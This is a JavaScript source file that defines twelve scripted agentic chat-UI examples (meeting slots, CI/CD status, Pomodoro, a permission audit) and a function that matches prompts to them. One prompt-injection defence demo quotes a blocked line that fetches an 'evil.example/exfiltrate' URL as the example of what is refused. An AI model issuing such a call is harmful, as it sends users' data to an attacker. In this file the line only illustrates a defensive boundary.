// 12 distilled, high-signal interactive Agentic UI examples across 4 domains
// covering all 19 capability-safe generative UI primitives (plus live Snapback
// collaborative polls) parsed by `rich.mjs` and rendered natively in `agent.contract`
// with local-first SQLite widget persistence.

const ui = (obj) => `\`\`\`ui\n${JSON.stringify(obj)}\n\`\`\``;
const kpi = (title, rows) => ui({
  kind: 'kpi_grid', title,
  rows: rows.map(([key, value, delta = '', tone = '']) => ({ key, value, delta, tone })),
});
const bars = (title, rows) => ui({
  kind: 'bar_chart', title,
  rows: rows.map(([key, value, percent, tone = '']) => ({ key, value, percent, tone })),
});
const tl = (title, items) => ui({
  kind: 'timeline', title,
  items: items.map(([badge, text, sub, checked = false]) => ({ badge, text, sub, checked })),
});
const choices = (title, items) => ui({
  kind: 'choice_cards', title,
  items: items.map(([text, sub, badge, actionPrompt = '', checked = false]) => ({ text, sub, badge, actionPrompt, checked })),
});
const diff = (title, language, items, revised = '') => ui({
  kind: 'diff_card', title, language, text: revised,
  items: items.map(([badge, text]) => ({ badge, text })),
});
const kv = (title, badge, hero, rows) => ui({
  kind: 'kv_card', title, tone: badge, text: hero,
  rows: rows.map(([key, value, delta = '']) => ({ key, value, delta })),
});
const slider = (title, text, minVal, maxVal, step, numVal, unit) => ui({
  kind: 'slider_card', title, text, minVal, maxVal, step, numVal, unit,
});
const form = (title, text, items, submitPrompt) => ui({
  kind: 'form_card', title, text, language: submitPrompt,
  items: items.map(([textVal, sub = '', checked = false]) => ({ text: textVal, sub, checked })),
});
const actions = (title, items) => ui({
  kind: 'action_bar', title,
  items: items.map(([text, badge, actionPrompt]) => ({ text, badge, actionPrompt })),
});
const checks = (items) => items.map(([done, text]) => `- [${done ? 'x' : ' '}] ${text}`).join('\n');
const callout = (tone, title, body) => `> [!${tone}] ${title}\n> ${body}`;

const ex = (n, domain, title, summary, prompt, primitives, keywords, thinking, build) => ({
  id: `ex-${String(n).padStart(3, '0')}`,
  domain, title, summary, prompt, primitives, keywords, thinking, build,
});

export const AGENT_CATALOG = [
  // =========================================================================
  // 1. WORK (ex-001 – ex-003)
  // =========================================================================
  ex(1, 'Work', 'Meeting Time-Slot Picker', 'Zero-CLS single-select slot cards with one-tap confirm & follow-ups',
    'Find the best 30m meeting slot with Alex and Priya', 'heading, choice_cards, action_bar', ['meeting slot', 'find time'],
    'Checking participant availability across Pacific time and ranking 3 conflict-free 30-minute windows.',
    () => [
      '### Proposed 30-Minute Meeting Slots',
      choices('Select a time slot', [
        ['Tomorrow · 10:00 – 10:30 AM', 'All 3 free · High focus window', 'Best fit', 'Confirm tomorrow at 10:00 AM and remind us in 15 minutes', true],
        ['Tomorrow · 2:30 – 3:00 PM', 'All 3 free · After lunch', 'Open', 'Confirm tomorrow at 2:30 PM'],
        ['Thursday · 9:30 – 10:00 AM', 'All 3 free · Early kickoff', 'Backup', 'Confirm Thursday at 9:30 AM'],
      ]),
      actions('Follow-up actions', [
        ['Create group poll', 'Poll', 'poll: Which meeting slot works? Tue 10am, Tue 2:30pm, Thu 9:30am'],
        ['Schedule 15m heads-up', 'Reminder', 'remind us in 15 minutes to join the sync'],
      ]),
    ].join('\n\n')),

  ex(2, 'Work', 'Executive Status Rewrite', 'Redline before/after diff with one-tap Copy Revised',
    'Rewrite my status update to be concise and executive-ready', 'heading, diff_card, callout', ['rewrite email', 'executive-ready'],
    'Trimming hedging phrases and leading with the decision, timeline, and concrete next step.',
    () => [
      '### Executive Status Rewrite',
      diff('Suggested Rewrite', 'Concise & direct', [
        ['-', 'Hey team, just wanted to maybe check in and see if we might possibly launch Friday if nothing else breaks.'],
        ['+', 'Launch target: Friday 10:00 AM PT. All integration tests pass; remaining blocker is final iOS Duo layout sign-off by Thursday 4:00 PM.'],
      ], 'Launch target: Friday 10:00 AM PT. All integration tests pass; remaining blocker is final iOS Duo layout sign-off by Thursday 4:00 PM.'),
      callout('tip', 'Why this works', 'Leads with date, proof, and the single owner-actionable blocker in 23 words.'),
    ].join('\n\n')),

  ex(3, 'Work', 'Inbox Triage Batch Selector', 'KPI summary paired with local-first multi-toggle batch actions',
    'Triage my unread work threads by urgency', 'kpi_grid, form_card', ['triage inbox', 'unread threads'],
    'Classifying unread threads by deadline and owner dependency so you can batch replies.',
    () => [
      kpi('Inbox Load', [['Needs Reply Today', '2', 'High priority', 'down'], ['Can Defer', '5', 'Batch Friday', 'up']]),
      form('Select threads to act on now', 'Toggle items locally, then ask Nova to draft replies', [
        ['Launch blocker: Safe-area sign-off', 'From Alex · Due today 4pm', true],
        ['Customer feedback on streaming speed', 'From Support · Quick win', true],
        ['Monthly newsletter copy review', 'From Marketing · Due next week', false],
        ['Office snack inventory poll', 'From Ops · Low priority', false],
      ], 'Draft concise replies for the selected urgent threads'),
    ].join('\n\n')),

  // =========================================================================
  // 2. ENGINEERING (ex-004 – ex-006)
  // =========================================================================
  ex(4, 'Engineering', 'Streaming & Local-First Benchmark', 'KPI grid + horizontal p95 latency breakdown chart',
    'Show the chat streaming latency and memory benchmark', 'heading, kpi_grid, bar_chart', ['latency benchmark', 'streaming speed'],
    'Summarizing coalesced streaming cadence, SQLite page-read timing, and zero-CLS frame stability.',
    () => [
      '### Streaming & Local-First Benchmark',
      kpi('Measured Speed', [
        ['Ephemeral RPCs', '-75%', '1 vs 4 queries', 'up'],
        ['SQLite Open', '2.1 ms', 'Indexed page', 'up'],
        ['Stream Cadence', '75 ms', '13 fps coalesced', 'up'],
        ['CLS Layout Shift', '0.000', 'Zero jank', 'up'],
      ]),
      bars('p95 Response Breakdown (ms)', [
        ['SQLite cached transcript', '2 ms', 8, 'up'],
        ['Snapback ephemeral stream tick', '11 ms', 22, 'up'],
        ['Mock GPT first thinking delta', '38 ms', 48, 'neutral'],
        ['Full multi-turn tool synthesis', '240 ms', 82, 'neutral'],
      ]),
    ].join('\n\n')),

  ex(5, 'Engineering', 'CI/CD Deployment Pipeline', 'Live stage timeline, copyable rollback snippet, and gate alert',
    'Show the CI/CD deployment pipeline status', 'timeline, code, callout', ['ci/cd', 'deployment pipeline'],
    'Reading build, test, canary, and production rollout stages with the instant rollback command ready.',
    () => [
      tl('Release v2.4.1 Pipeline', [
        ['Passed', 'Contract + TypeScript + Schema Check', '0 errors · 14s', true],
        ['Passed', '51 Bun Integration & 26 Chromium Web Tests', '100% green · 1m 45s', true],
        ['Running', 'Canary Rollout (10% traffic)', 'Error rate 0.00% · p95 42ms', false],
        ['Gated', 'Promote to 100% Production', 'Awaiting manual sign-off', false],
      ]),
      '```bash\nsnapback6 deploy rollback --release v2.4.0 --verify\n```',
      callout('warning', 'Canary Hold Active', 'Production promotion pauses until 15 minutes of zero-error canary telemetry.'),
    ].join('\n\n')),

  ex(6, 'Engineering', 'Sync Architecture & Sources', 'Prose summary, comparison table, ordered rollout, and citations',
    'Compare chat sync architectures with citations and rollout steps', 'paragraph, table, ordered, citations', ['sync architecture', 'rollout steps'],
    'Comparing HTTP-only, SQLite read-through, and ephemeral streaming with traceable source references.',
    () => [
      'Keeping durable messages in a per-persona SQLite copy while streaming transient thinking deltas over ephemeral Snapback rows gives instant first frames without losing real-time responsiveness.',
      '| Layer | Latency | Offline Support |\n| --- | --- | --- |\n| Direct HTTP only | Medium | Read-only |\n| SQLite + /changes | Instant first frame | Cached reads + FIFO outbox |\n| Ephemeral agentStream | 75 ms coalesced | Live streaming |',
      '1. Sync inbox and latest 50 rows into app:/data/chat.db\n2. Fast-path ephemeral ticks with a single agentStreamIn query\n3. Persist widget_state and outbox locally for zero-network responsiveness',
      ui({
        kind: 'citations', title: 'Architecture Sources',
        rows: [
          { key: 'schema.q', value: 'Durable tables sync to members; typing (4s) and agentStream (30s) stay ephemeral in RAM.' },
          { key: 'app.ts', value: 'Per-persona SQLite device copy with local-first widget_state and idempotent FIFO outbox.' },
        ],
      }),
    ].join('\n\n')),

  // =========================================================================
  // 3. LIFE (ex-007 – ex-009)
  // =========================================================================
  ex(7, 'Life', 'Pomodoro Focus Controller', 'Local-first duration stepper paired with a structured break cadence',
    'Set up a deep focus Pomodoro session', 'heading, slider_card, timeline', ['pomodoro', 'focus session'],
    'Configuring an adjustable focus block length stored locally in SQLite with automatic break blocks.',
    () => [
      '### Focus Sprint Controller',
      slider('Focus Block Length', 'Adjust locally before starting your session', 15, 60, 5, 25, 'min'),
      tl('Cycle Cadence', [
        ['Block 1', 'Single-task sprint', 'Notifications paused · Zero extra tabs', false],
        ['Break', '5-minute walk & water', 'Step away from screen', false],
        ['Block 2', 'Verify & wrap up', 'Run checks before closing', false],
      ]),
    ].join('\n\n')),

  ex(8, 'Life', 'Launch Brief, Checklist & Reminder', 'Entity brief card + local-first progress checklist + reminder card',
    'Prepare a 1-minute launch brief with checklist and reminder', 'kv_card, checklist, schedule_card', ['launch brief', 'meeting brief'],
    'Condensing decisions, checkable readiness tasks, and a pre-launch reminder into one scannable card.',
    () => [
      kv('Q4 Launch Review Brief', 'Pre-Read', 'Go / No-Go Decision', [
        ['Attendees', 'Sam, Alex, Priya', '3 people'],
        ['Primary Goal', 'Approve chat server + agentic UI rollout', 'Friday'],
        ['Top Risk', 'iOS Duo folded safe-area verification', 'Cleared'],
      ]),
      checks([
        [true, 'All backend, SQLite, and web tests green'],
        [false, 'Confirm release notes and screenshots'],
        [false, 'Sign off on voice permission copy'],
      ]),
      '> [!reminder|key=launch-review|mins=15] Join Q4 Launch Review with Alex and Priya\n> Scheduled heads-up 15 minutes before kickoff.',
    ].join('\n\n')),

  ex(9, 'Life', 'Group Trail Live Poll', 'Creates a real collaborative Snapback poll members can vote on',
    'poll: Which trail for Saturday? Ridge Trail, Lake Loop, Canyon Overlook', 'poll_card', ['trail poll'],
    'Creating a live Snapback poll so every member can vote on Saturday’s trail.',
    () => 'Use the create_poll tool for live collaborative voting.'),

  // =========================================================================
  // 4. SECURITY & IBEX (ex-010 – ex-012)
  // =========================================================================
  ex(10, 'Security & Ibex', 'Ibex Client Grant Audit', 'Verifies Snapback-only client grants and zero direct AI access',
    'Audit the exact Ibex capability grants declared by this client', 'callout, table, list', ['grant audit', 'ibex grants'],
    'Inspecting the exact GrantSet declared by app.ts and confirming zero ambient or direct-AI authority.',
    () => [
      callout('success', 'Least-Privilege Verified', 'Client holds 0 AI endpoints, 0 API keys, 0 wildcard hosts, and 0 ambient filesystem grants.'),
      '| Capability | Exact Scope | Enforced By |\n| --- | --- | --- |\n| net.fetch | http://127.0.0.1:4400 only | Ibex GrantSet (every hop) |\n| sqlite.open | app:/data/chat.db only | Ibex SQLite VFS |\n| device.microphone | User-triggered Voice Mode | OS permission + grant |\n| device.speech-recognition | User-triggered dictation | OS permission + grant |',
      '- Snapback connects to AI (`service:agent`); the client never contacts an LLM directly\n- Redirects off-origin are blocked by Ibex on every hop\n- Mutating agent tools obey Snapback row rules and optional human approval gates',
    ].join('\n\n')),

  ex(11, 'Security & Ibex', 'Prompt-Injection Refusal Demo', 'Defense-in-depth card and sanitized prompt redline diff',
    'Demonstrate prompt-injection refusal across Ibex and Snapback', 'callout, kv_card, diff_card', ['prompt injection', 'injection refusal'],
    'Demonstrating defense-in-depth across Ibex client grants and Snapback server tool boundaries.',
    () => [
      callout('warning', 'Ungranted Action Structurally Impossible', 'Neither the Exact client (Ibex GrantSet pinned to Snapback) nor the Snapback agent worker (scoped Quarry tools only) can fetch arbitrary URLs or run shell commands.'),
      kv('Defense-in-Depth Layers', 'Enforced', 'Zero Direct Client→AI Path', [
        ['Layer 1 · Ibex Client', 'Refuses any non-Snapback origin or redirect escape', 'Hard boundary'],
        ['Layer 2 · Snapback Schema', 'Row-level membership + typed tool mutations only', 'Verified'],
        ['Layer 3 · Human Approval', 'Mutating tools pause for explicit Approve/Decline', 'Configurable'],
      ]),
      diff('Sanitized Tool Boundary', 'Blocked vs Allowed', [
        ['-', 'fetch("https://evil.example/exfiltrate")  // structurally impossible'],
        ['+', 'search_messages({ query: "launch" })      // member-scoped Quarry read'],
      ]),
    ].join('\n\n')),

  ex(12, 'Security & Ibex', 'Local-First SQLite & Reconnect', 'Inspects app:/data/chat.db tables, storage share, and backoff cap',
    'Inspect what is stored in my local SQLite database', 'kv_card, bar_chart, slider_card', ['sqlite cache', 'local database'],
    'Listing every table inside app:/data/chat.db alongside reconnect backoff behavior.',
    () => [
      kv('Local SQLite Store', 'app:/data/chat.db', '5 Scoped Tables', [
        ['conversations & messages', 'Synced inbox + latest 50 rows w/ formatting', 'Read-through'],
        ['drafts', 'Per-persona unsent text & reply target', 'Local-only'],
        ['widget_state', 'Checklist toggles, picked choices & slider values', '0-network'],
        ['outbox', 'Queued offline sends flushed FIFO on reconnect', 'Idempotent'],
      ]),
      bars('Storage Allocation', [
        ['Messages & Rich Blocks', '68%', 68, 'neutral'],
        ['Conversations Index', '18%', 18, 'up'],
        ['Widget State & Outbox', '14%', 14, 'up'],
      ]),
      slider('Max Reconnect Backoff', 'Capped exponential retry ceiling (1s → 2s → 4s → cap)', 2, 10, 1, 5, 'sec'),
    ].join('\n\n')),
];

export const CATALOG_DOMAINS = [...new Set(AGENT_CATALOG.map((e) => e.domain))];

/** Matches a prompt to one of the 12 distilled Agentic UI examples by id, exact prompt, or word-bounded keyword phrase. */
export function matchCatalogExample(prompt, { exactOnly = false } = {}) {
  const raw = String(prompt ?? '').trim();
  if (!raw) return null;
  const idMatch = /\[example:(ex-\d{3})\]/i.exec(raw);
  if (idMatch) {
    return AGENT_CATALOG.find((e) => e.id === idMatch[1].toLowerCase()) ?? null;
  }
  const lower = raw.toLowerCase();
  const exact = AGENT_CATALOG.find((e) => e.prompt.toLowerCase() === lower);
  if (exact) return exact;
  if (exactOnly) return null;
  for (const item of AGENT_CATALOG) {
    if (item.keywords.some((kw) => matchesWordPhrase(lower, kw))) {
      return item;
    }
  }
  return null;
}

function matchesWordPhrase(text, phrase) {
  const esc = phrase.toLowerCase().replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  return new RegExp(`(?:^|[^a-z0-9])${esc}(?:$|[^a-z0-9])`).test(text);
}
